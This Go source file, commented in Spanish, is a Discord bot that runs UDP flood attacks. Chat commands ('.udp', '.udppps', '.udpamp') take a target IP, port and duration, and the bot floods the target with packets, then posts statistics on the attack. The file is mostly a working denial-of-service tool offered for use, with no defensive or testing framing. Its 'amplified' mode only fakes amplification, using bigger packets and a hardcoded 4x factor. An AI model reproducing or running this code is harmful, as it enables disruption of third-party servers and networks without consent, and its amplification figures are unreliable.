package main

import (
	"bufio"
	"fmt"
	"log"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/bwmarrin/discordgo"
)

// Estructura para manejar ataques UDP
type UDPAttack struct {
	Active    bool
	IP        string
	Port      int
	Duration  int
	StartTime time.Time
	StopChan  chan bool
	Mutex     sync.RWMutex
	Type      string
}

// UDPStats contiene estadísticas del ataque
type UDPStats struct {
	PacketsSent         int
	BytesSent           int64
	AverageSpeed        float64
	EarlyStop           bool
	AmplificationFactor float64
}

// Variables globales
var (
	udpAttack   *UDPAttack
	attackMutex sync.Mutex
)

func main() {
	// Cargar token
	token, err := loadToken()
	if err != nil {
		log.Fatal("❌ Error cargando token:", err)
	}

	// Crear sesión de Discord
	dg, err := discordgo.New("Bot " + token)
	if err != nil {
		log.Fatal("❌ Error creando sesión de Discord:", err)
	}

	// Inicializar estructura UDP
	udpAttack = &UDPAttack{
		StopChan: make(chan bool, 1),
	}

	// Registrar handlers de eventos
	dg.AddHandler(messageCreate)
	dg.AddHandler(ready)

	// Abrir conexión
	err = dg.Open()
	if err != nil {
		log.Fatal("❌ Error abriendo conexión:", err)
	}
	defer dg.Close()

	// Esperar señal para cerrar
	fmt.Println("🤖 Bot está ejecutándose. Presiona CTRL+C para salir.")
	sc := make(chan os.Signal, 1)
	signal.Notify(sc, syscall.SIGINT, syscall.SIGTERM, os.Interrupt)
	<-sc

	fmt.Println("👋 Cerrando bot...")
}

// loadToken carga el token desde token.txt
func loadToken() (string, error) {
	file, err := os.Open("token.txt")
	if err != nil {
		if os.IsNotExist(err) {
			// Crear archivo si no existe
			file, err = os.Create("token.txt")
			if err != nil {
				return "", fmt.Errorf("no se pudo crear token.txt: %v", err)
			}
			defer file.Close()

			// Pedir token al usuario
			fmt.Println("🔑 No se encontró token.txt")
			fmt.Print("Por favor, ingresa tu token de Discord: ")
			
			scanner := bufio.NewScanner(os.Stdin)
			if scanner.Scan() {
				token := strings.TrimSpace(scanner.Text())
				
				// Guardar token
				_, err = file.WriteString(token)
				if err != nil {
					return "", fmt.Errorf("error guardando token: %v", err)
				}
				fmt.Println("✅ Token guardado en token.txt")
				return token, nil
			}
		}
		return "", fmt.Errorf("error abriendo token.txt: %v", err)
	}
	defer file.Close()

	// Leer token del archivo
	scanner := bufio.NewScanner(file)
	if scanner.Scan() {
		return strings.TrimSpace(scanner.Text()), nil
	}

	return "", fmt.Errorf("token.txt está vacío")
}

// ready se ejecuta cuando el bot está listo
func ready(s *discordgo.Session, event *discordgo.Ready) {
	fmt.Printf("🎉 Logeado como: %v\n", event.User.Username)
	
	// Actualizar estado
	err := s.UpdateGameStatus(0, "⚡ Usa .help para comandos")
	if err != nil {
		fmt.Println("❌ Error actualizando estado:", err)
	}
}

// messageCreate maneja los mensajes
func messageCreate(s *discordgo.Session, m *discordgo.MessageCreate) {
	// Ignorar mensajes del bot mismo
	if m.Author.ID == s.State.User.ID {
		return
	}

	// Verificar si el mensaje es un comando
	content := strings.TrimSpace(m.Content)
	
	if strings.HasPrefix(content, ".udp ") {
		handleUDPCommand(s, m, content[5:], "standard")
	} else if strings.HasPrefix(content, ".udppps ") {
		handleUDPCommand(s, m, content[8:], "highpps")
	} else if strings.HasPrefix(content, ".udpamp ") {
		handleUDPCommand(s, m, content[8:], "amplified")
	} else if content == ".stop" {
		handleStopCommand(s, m)
	} else if content == ".status" {
		handleStatusCommand(s, m)
	} else if content == ".help" {
		handleHelpCommand(s, m)
	}
}

// handleUDPCommand maneja los comandos UDP
func handleUDPCommand(s *discordgo.Session, m *discordgo.MessageCreate, args string, attackType string) {
	// Parsear argumentos
	parts := strings.Fields(args)
	if len(parts) < 3 {
		sendErrorMessage(s, m.ChannelID, "❌ **Faltan parámetros!**\n\n**Uso correcto:**\n```\n.udp IP PORT TIME\n.udppps IP PORT TIME\n.udpamp IP PORT TIME\n```\n**Ejemplo:**\n```\n.udp 192.168.1.100 80 30\n.udpamp 192.168.1.100 80 30\n```")
		return
	}

	ip := parts[0]
	port, err := strconv.Atoi(parts[1])
	if err != nil || port < 1 || port > 65535 {
		sendErrorMessage(s, m.ChannelID, "❌ **Puerto inválido!**\nEl puerto debe ser un número entre 1 y 65535")
		return
	}

	duration, err := strconv.Atoi(parts[2])
	if err != nil || duration < 5 || duration > 300 {
		sendErrorMessage(s, m.ChannelID, "❌ **Tiempo inválido!**\nLa duración debe ser entre 5 y 300 segundos")
		return
	}

	// Verificar si ya hay un ataque activo
	attackMutex.Lock()
	if udpAttack.Active {
		attackMutex.Unlock()
		sendErrorMessage(s, m.ChannelID, "⚠️ **Ya hay un ataque en curso!**\nUsa `.stop` para detenerlo primero")
		return
	}

	// Configurar nuevo ataque
	udpAttack.Active = true
	udpAttack.IP = ip
	udpAttack.Port = port
	udpAttack.Duration = duration
	udpAttack.StartTime = time.Now()
	udpAttack.Type = attackType
	attackMutex.Unlock()

	// Enviar mensaje de inicio
	attackName := getAttackName(attackType)

	embed := &discordgo.MessageEmbed{
		Title:       "🚀 **ATAQUE INICIADO**",
		Description: fmt.Sprintf("**%s** activado correctamente!", attackName),
		Color:       0x00ff00,
		Fields: []*discordgo.MessageEmbedField{
			{
				Name:   "🎯 **Target**",
				Value:  fmt.Sprintf("`%s:%d`", ip, port),
				Inline: true,
			},
			{
				Name:   "⏱️ **Duración**",
				Value:  fmt.Sprintf("`%d segundos`", duration),
				Inline: true,
			},
			{
				Name:   "⚡ **Tipo**",
				Value:  fmt.Sprintf("`%s`", attackName),
				Inline: true,
			},
		},
		Footer: &discordgo.MessageEmbedFooter{
			Text:    "Usa .stop para cancelar • " + time.Now().Format("15:04:05"),
		},
	}

	msg, err := s.ChannelMessageSendEmbed(m.ChannelID, embed)
	if err != nil {
		log.Println("Error enviando embed:", err)
		return
	}

	// Iniciar ataque en goroutine
	go func() {
		var stats UDPStats
		
		switch attackType {
		case "standard":
			stats = startUDPAttack(ip, port, duration, false, udpAttack.StopChan)
		case "highpps":
			stats = startUDPAttack(ip, port, duration, true, udpAttack.StopChan)
		case "amplified":
			stats = startAmplifiedUDPAttack(ip, port, duration, udpAttack.StopChan)
		}
		
		// Actualizar mensaje con resultados
		embed.Fields = append(embed.Fields, []*discordgo.MessageEmbedField{
			{
				Name:   "📦 **Paquetes Enviados**",
				Value:  fmt.Sprintf("`%d`", stats.PacketsSent),
				Inline: true,
			},
			{
				Name:   "📊 **Bytes Enviados**",
				Value:  fmt.Sprintf("`%.2f MB`", float64(stats.BytesSent)/(1024*1024)),
				Inline: true,
			},
			{
				Name:   "📡 **Velocidad Promedio**",
				Value:  fmt.Sprintf("`%.2f MB/s`", stats.AverageSpeed),
				Inline: true,
			},
		}...)

		if stats.AmplificationFactor > 0 {
			embed.Fields = append(embed.Fields, &discordgo.MessageEmbedField{
				Name:   "🎪 **Factor de Amplificación**",
				Value:  fmt.Sprintf("`%.2fx`", stats.AmplificationFactor),
				Inline: true,
			})
		}

		if stats.EarlyStop {
			embed.Title = "🛑 **ATAQUE DETENIDO**"
			embed.Description = "Ataque cancelado manualmente"
			embed.Color = 0xffa500
		} else {
			embed.Title = "✅ **ATAQUE COMPLETADO**"
			embed.Description = "Ataque finalizado exitosamente!"
			embed.Color = 0x00ff00
		}

		_, err = s.ChannelMessageEditEmbed(m.ChannelID, msg.ID, embed)
		if err != nil {
			log.Println("Error editando mensaje:", err)
		}

		// Resetear estado
		attackMutex.Lock()
		udpAttack.Active = false
		attackMutex.Unlock()
	}()
}

// handleStopCommand maneja el comando .stop
func handleStopCommand(s *discordgo.Session, m *discordgo.MessageCreate) {
	attackMutex.Lock()
	defer attackMutex.Unlock()

	if !udpAttack.Active {
		sendErrorMessage(s, m.ChannelID, "❌ **No hay ningún ataque activo!**")
		return
	}

	// Enviar señal de parada
	select {
	case udpAttack.StopChan <- true:
	default:
	}

	embed := &discordgo.MessageEmbed{
		Title:       "🛑 **DETENIENDO ATAQUE**",
		Description: "Enviando señal de parada...",
		Color:       0xffa500,
		Footer: &discordgo.MessageEmbedFooter{
			Text:    "Por favor espera • " + time.Now().Format("15:04:05"),
		},
	}

	s.ChannelMessageSendEmbed(m.ChannelID, embed)
}

// handleStatusCommand maneja el comando .status
func handleStatusCommand(s *discordgo.Session, m *discordgo.MessageCreate) {
	attackMutex.Lock()
	defer attackMutex.Unlock()

	embed := &discordgo.MessageEmbed{
		Title: "📊 **ESTADO DEL SISTEMA**",
		Color: 0x0099ff,
		Fields: []*discordgo.MessageEmbedField{
			{
				Name:   "⚡ **Ataque UDP**",
				Value:  "🔴 **INACTIVO**",
				Inline: true,
			},
		},
		Footer: &discordgo.MessageEmbedFooter{
			Text:    "Estado actual • " + time.Now().Format("15:04:05"),
		},
	}

	if udpAttack.Active {
		elapsed := time.Since(udpAttack.StartTime)
		remaining := time.Duration(udpAttack.Duration)*time.Second - elapsed
		
		if remaining < 0 {
			remaining = 0
		}

		embed.Fields[0].Value = "🟢 **ACTIVO**"
		embed.Fields = append(embed.Fields, []*discordgo.MessageEmbedField{
			{
				Name:   "🎯 **Target**",
				Value:  fmt.Sprintf("`%s:%d`", udpAttack.IP, udpAttack.Port),
				Inline: true,
			},
			{
				Name:   "⏱️ **Tiempo Transcurrido**",
				Value:  fmt.Sprintf("`%s`", formatDuration(elapsed)),
				Inline: true,
			},
			{
				Name:   "⏳ **Tiempo Restante**",
				Value:  fmt.Sprintf("`%s`", formatDuration(remaining)),
				Inline: true,
			},
			{
				Name:   "⚡ **Tipo**",
				Value:  fmt.Sprintf("`%s`", getAttackName(udpAttack.Type)),
				Inline: true,
			},
		}...)
		embed.Color = 0x00ff00
	}

	s.ChannelMessageSendEmbed(m.ChannelID, embed)
}

// handleHelpCommand maneja el comando .help
func handleHelpCommand(s *discordgo.Session, m *discordgo.MessageCreate) {
	embed := &discordgo.MessageEmbed{
		Title:       "🛠️ **COMANDOS DISPONIBLES**",
		Description: "Lista de todos los comandos del bot:",
		Color:       0x0099ff,
		Fields: []*discordgo.MessageEmbedField{
			{
				Name:  "🎯 **.udp IP PORT TIME**",
				Value: "Inicia ataque UDP estándar\n`Ejemplo: .udp 192.168.1.100 80 30`",
			},
			{
				Name:  "⚡ **.udppps IP PORT TIME**",
				Value: "Inicia ataque UDP High-PPS\n`Ejemplo: .udppps 192.168.1.100 80 30`",
			},
			{
				Name:  "💥 **.udpamp IP PORT TIME**",
				Value: "Inicia ataque UDP Amplificado\n`Ejemplo: .udpamp 192.168.1.100 80 30`",
			},
			{
				Name:  "🛑 **.stop**",
				Value: "Detiene el ataque en curso",
			},
			{
				Name:  "📊 **.status**",
				Value: "Muestra el estado actual del sistema",
			},
			{
				Name:  "❓ **.help**",
				Value: "Muestra esta ayuda",
			},
		},
		Footer: &discordgo.MessageEmbedFooter{
			Text:    "Bot desarrollado en Go • " + time.Now().Format("15:04:05"),
		},
	}

	s.ChannelMessageSendEmbed(m.ChannelID, embed)
}

// sendErrorMessage envía un mensaje de error
func sendErrorMessage(s *discordgo.Session, channelID, message string) {
	embed := &discordgo.MessageEmbed{
		Title:       "❌ **ERROR**",
		Description: message,
		Color:       0xff0000,
		Footer: &discordgo.MessageEmbedFooter{
			Text:    "Usa .help para ayuda • " + time.Now().Format("15:04:05"),
		},
	}

	s.ChannelMessageSendEmbed(channelID, embed)
}

// startUDPAttack inicia el ataque UDP normal
func startUDPAttack(ip string, port int, duration int, highPPS bool, stopChan chan bool) UDPStats {
	var stats UDPStats
	packetSize := 1024
	
	if highPPS {
		packetSize = 512
	}

	// Crear socket UDP
	conn, err := net.Dial("udp", fmt.Sprintf("%s:%d", ip, port))
	if err != nil {
		log.Printf("Error creando socket UDP: %v", err)
		return stats
	}
	defer conn.Close()

	// Buffer de datos
	data := make([]byte, packetSize)
	for i := range data {
		data[i] = byte(i % 256)
	}

	startTime := time.Now()
	interval := time.Millisecond
	if highPPS {
		interval = time.Microsecond * 500
	}

	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	for {
		select {
		case <-ticker.C:
			_, err := conn.Write(data)
			if err != nil {
				continue
			}

			stats.PacketsSent++
			stats.BytesSent += int64(len(data))

			// Verificar tiempo
			if time.Since(startTime) >= time.Duration(duration)*time.Second {
				totalTime := time.Since(startTime).Seconds()
				if totalTime > 0 {
					stats.AverageSpeed = float64(stats.BytesSent) / (totalTime * 1024 * 1024)
				}
				return stats
			}

		case <-stopChan:
			totalTime := time.Since(startTime).Seconds()
			if totalTime > 0 {
				stats.AverageSpeed = float64(stats.BytesSent) / (totalTime * 1024 * 1024)
			}
			stats.EarlyStop = true
			return stats
		}
	}
}

// startAmplifiedUDPAttack inicia ataque UDP amplificado
func startAmplifiedUDPAttack(targetIP string, targetPort int, duration int, stopChan chan bool) UDPStats {
	var stats UDPStats
	
	// Simular amplificación (en entorno real sería diferente)
	conn, err := net.Dial("udp", fmt.Sprintf("%s:%d", targetIP, targetPort))
	if err != nil {
		log.Printf("Error creando socket UDP: %v", err)
		return stats
	}
	defer conn.Close()

	// Paquete más grande para simular amplificación
	packetSize := 4096
	data := make([]byte, packetSize)
	for i := range data {
		data[i] = byte(i % 256)
	}

	startTime := time.Now()
	ticker := time.NewTicker(time.Millisecond * 5)
	defer ticker.Stop()

	for {
		select {
		case <-ticker.C:
			_, err := conn.Write(data)
			if err != nil {
				continue
			}

			stats.PacketsSent++
			stats.BytesSent += int64(len(data))
			stats.AmplificationFactor = 4.0 // Simular 4x de amplificación

			// Verificar tiempo
			if time.Since(startTime) >= time.Duration(duration)*time.Second {
				totalTime := time.Since(startTime).Seconds()
				if totalTime > 0 {
					stats.AverageSpeed = float64(stats.BytesSent) / (totalTime * 1024 * 1024)
				}
				return stats
			}

		case <-stopChan:
			totalTime := time.Since(startTime).Seconds()
			if totalTime > 0 {
				stats.AverageSpeed = float64(stats.BytesSent) / (totalTime * 1024 * 1024)
			}
			stats.EarlyStop = true
			return stats
		}
	}
}

// getAttackName devuelve nombre legible del tipo de ataque
func getAttackName(attackType string) string {
	switch attackType {
	case "standard":
		return "UDP Estándar"
	case "highpps":
		return "UDP High-PPS"
	case "amplified":
		return "UDP Amplificado"
	default:
		return "Desconocido"
	}
}

// formatDuration formatea la duración
func formatDuration(d time.Duration) string {
	d = d.Round(time.Second)
	m := d / time.Minute
	d -= m * time.Minute
	s := d / time.Second

	if m > 0 {
		return fmt.Sprintf("%02d:%02d", m, s)
	}
	return fmt.Sprintf("%02ds", s)
}
